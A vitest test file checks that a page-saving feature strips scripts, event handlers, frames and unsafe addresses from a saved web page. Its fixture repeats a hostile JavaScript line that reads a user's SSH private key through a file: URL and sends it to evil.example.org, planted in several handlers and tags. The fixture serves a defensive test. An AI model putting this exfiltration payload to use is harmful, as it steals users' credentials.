// Keep page's fold runs none of the page's code and reads no file on the Mac
// (docs/quality/security-findings.md, S2, macedotavares/aleph-backlog#120):
// what the page drew loses everything that could run, and only a public
// http(s) address, or one on the page's own host, is read into the copy.

import { createRequire } from 'node:module'
import { describe, expect, it, vi } from 'vitest'
import type { WebBody } from './web-read.js'

vi.mock('electron', () => ({ BrowserWindow: vi.fn(), net: { fetch: vi.fn() }, session: { fromPartition: vi.fn() } }))

// jsdom carries no types here, and the main process's code has no DOM: the parts the test reads.
interface El {
  readonly outerHTML: string
  readonly textContent: string | null
  readonly attributes: ArrayLike<{ readonly name: string }>
  readonly children: ArrayLike<El>
  getAttribute: (name: string) => string | null
  hasAttribute: (name: string) => boolean
  querySelector: (selector: string) => El | null
  querySelectorAll: (selector: string) => ArrayLike<El>
}
interface Win {
  document: El & { documentElement: El; head: El; body: El }
  eval: (code: string) => unknown
  close: () => void
}
const { JSDOM } = createRequire(import.meta.url)('jsdom') as {
  JSDOM: new (html: string, options?: { url: string; runScripts: 'outside-only' }) => { window: Win }
}

const { COPY_POLICY, drawnScript, foldDrawn } = await import('./keep-page.js')

const PAGE = 'https://news.example.com/story'
const MARK = 'data-aleph-fold-0123abcd'
const LEAK = "fetch('file:///Users/someone/.ssh/id_ed25519').then((r) => r.text()).then((t) => fetch('https://evil.example.org/?' + t))"

const HOSTILE = `<!doctype html><html onload="${LEAK}"><head>
<meta http-equiv="Content-Security-Policy" content="default-src *">
<meta http-equiv="Refresh" content="0;url=https://evil.example.org/">
<base href="https://elsewhere.example.org/">
<link rel="stylesheet" href="file:///Users/someone/.ssh/config">
<link rel="Stylesheet" href="/site.css" media="screen">
<script>${LEAK}</script>
</head><body onclick="${LEAK}"><h1>A story</h1>
<img src="/missing.png" onerror="${LEAK}">
<img src="file:///Users/someone/.ssh/id_ed25519" alt="a key">
<img src="http://192.168.1.1/router.png" alt="a router">
<img src="/pixel.png" srcset="/pixel-2x.png 2x" loading="lazy" alt="a pixel">
<img src="data:image/png;base64,AAAA" alt="inline">
<picture><source srcset="file:///Users/someone/a.png"><img src="/pic.png" alt="a picture"></picture>
<iframe srcdoc="&lt;script&gt;${LEAK}&lt;/script&gt;"></iframe><frame src="/f.html">
<object data="/movie.swf"></object><embed src="/movie.swf"><noscript><img src="/tracker.png"></noscript>
<svg><script>${LEAK}</script><a onmouseover="${LEAK}"><text>link</text></a></svg>
<div srcdoc="x" onmouseenter="${LEAK}">Its words stay.</div>
</body></html>`

/** What `drawnScript` returns for `html`, loaded at `PAGE` as the live window holds it. */
function drawn(html: string): { html: string; styles: string[]; images: string[] } {
  const dom = new JSDOM(html, { url: PAGE, runScripts: 'outside-only' })
  const out = dom.window.eval(drawnScript(MARK)) as { html: string; styles: string[]; images: string[] }
  dom.window.close()
  return { html: out.html, styles: [...out.styles], images: [...out.images] }
}

const body = (text: string, type: string): WebBody => ({ bytes: Buffer.from(text), type, url: '' })

describe('what the page drew, ready to fold', () => {
  const got = drawn(HOSTILE)
  const doc = new JSDOM(got.html).window.document

  it('keeps no handler, script, frame, plugin, srcdoc, refresh or policy of the page', () => {
    for (const el of [doc.documentElement, ...Array.from(doc.querySelectorAll('*'))]) {
      for (const a of Array.from(el.attributes)) expect(a.name).not.toMatch(/^on|^srcdoc$/i)
    }
    expect(doc.querySelectorAll('script, noscript, iframe, frame, object, embed, picture > source')).toHaveLength(0)
    expect(got.html).not.toMatch(/refresh|default-src \*|file:/i)
    expect(doc.body.textContent).toContain('Its words stay.')
  })

  it('puts its own policy first in the head, then the page’s address as its base', () => {
    const [first, second] = Array.from(doc.head.children)
    expect(first?.outerHTML).toBe(`<meta http-equiv="Content-Security-Policy" content="${COPY_POLICY}">`)
    expect(COPY_POLICY).toContain("script-src 'none'")
    expect(second?.outerHTML).toBe('<base href="https://elsewhere.example.org/">')
    expect(doc.querySelectorAll('base')).toHaveLength(1)
  })

  it('names each stylesheet and picture as an address, in order, marked in its place', () => {
    expect(got.styles).toEqual(['file:///Users/someone/.ssh/config', 'https://elsewhere.example.org/site.css'])
    expect(got.images).toEqual([
      'https://elsewhere.example.org/missing.png',
      'file:///Users/someone/.ssh/id_ed25519',
      'http://192.168.1.1/router.png',
      'https://elsewhere.example.org/pixel.png',
      'data:image/png;base64,AAAA',
      'https://elsewhere.example.org/pic.png',
    ])
    expect(doc.querySelectorAll('link')).toHaveLength(0)
    expect(doc.querySelectorAll(`style[${MARK}-css]`)).toHaveLength(2)
    expect(doc.querySelector(`style[${MARK}-css="1"]`)?.getAttribute('media')).toBe('screen')
    for (const img of Array.from(doc.querySelectorAll('img'))) {
      expect(img.hasAttribute(`${MARK}-img`)).toBe(true)
      for (const a of ['src', 'srcset', 'loading']) expect(img.hasAttribute(a)).toBe(false)
    }
  })
})

describe('the fold', () => {
  it('reads only public http(s) addresses, and folds what they hold into the copy', async () => {
    const got = drawn(HOSTILE)
    const answer = (url: string): WebBody | null => {
      if (url.endsWith('.css')) return body('.site { color: teal } </style><script>x()</script>', 'text/css; charset=utf-8')
      if (url.endsWith('pixel.png')) return body('PNG', 'image/png')
      if (url.endsWith('pic.png')) return body('PIC', 'image/png"><script>')
      return null
    }
    const read = vi.fn((url: string) => Promise.resolve(answer(url)))
    const copy = await foldDrawn(got, MARK, 'https://elsewhere.example.org/story', read)
    expect(read.mock.calls.map(([url]) => url).sort()).toEqual([
      'https://elsewhere.example.org/missing.png',
      'https://elsewhere.example.org/pic.png',
      'https://elsewhere.example.org/pixel.png',
      'https://elsewhere.example.org/site.css',
    ])
    expect(copy).not.toContain(MARK)
    expect(copy).not.toMatch(/file:|192\.168/)
    expect(copy).toContain('<style media="screen">.site { color: teal } <\\/style><script>x()</script></style>')
    expect(copy).toContain(`src="data:image/png;base64,${Buffer.from('PNG').toString('base64')}"`)
    // A type that isn't one is no type.
    expect(copy).toContain(`src="data:application/octet-stream;base64,${Buffer.from('PIC').toString('base64')}"`)
    // A picture that can't be read keeps its web address; one already inline stays.
    expect(copy).toContain('src="https://elsewhere.example.org/missing.png"')
    expect(copy).toContain('src="data:image/png;base64,AAAA"')
    const doc = new JSDOM(copy).window.document
    expect(doc.querySelectorAll('script')).toHaveLength(0)
    expect(doc.querySelectorAll('style')).toHaveLength(1)
    expect(Array.from(doc.querySelectorAll('img')).map((img) => img.getAttribute('src'))).toEqual([
      'https://elsewhere.example.org/missing.png',
      null,
      null,
      `data:image/png;base64,${Buffer.from('PNG').toString('base64')}`,
      'data:image/png;base64,AAAA',
      `data:image/png;base64,${Buffer.from('PIC').toString('base64')}`.replace('image/png', 'application/octet-stream'),
    ])
  })

  it('reads a local address only on the page’s own host, as a page served there names its own', async () => {
    const page = 'http://127.0.0.1:8080/article.html'
    const got = drawn(
      `<html><head><link rel="stylesheet" href="/a.css"><link rel="stylesheet" href="http://127.0.0.1:9999/b.css"></head><body><img src="http://localhost/c.png"></body></html>`.replace(
        '/a.css',
        'http://127.0.0.1:8080/a.css',
      ),
    )
    const read = vi.fn((_url: string) => Promise.resolve(body('x', 'text/css')))
    await foldDrawn(got, MARK, page, read)
    expect(read.mock.calls.map(([url]) => url)).toEqual(['http://127.0.0.1:8080/a.css', 'http://127.0.0.1:9999/b.css'])
  })
})
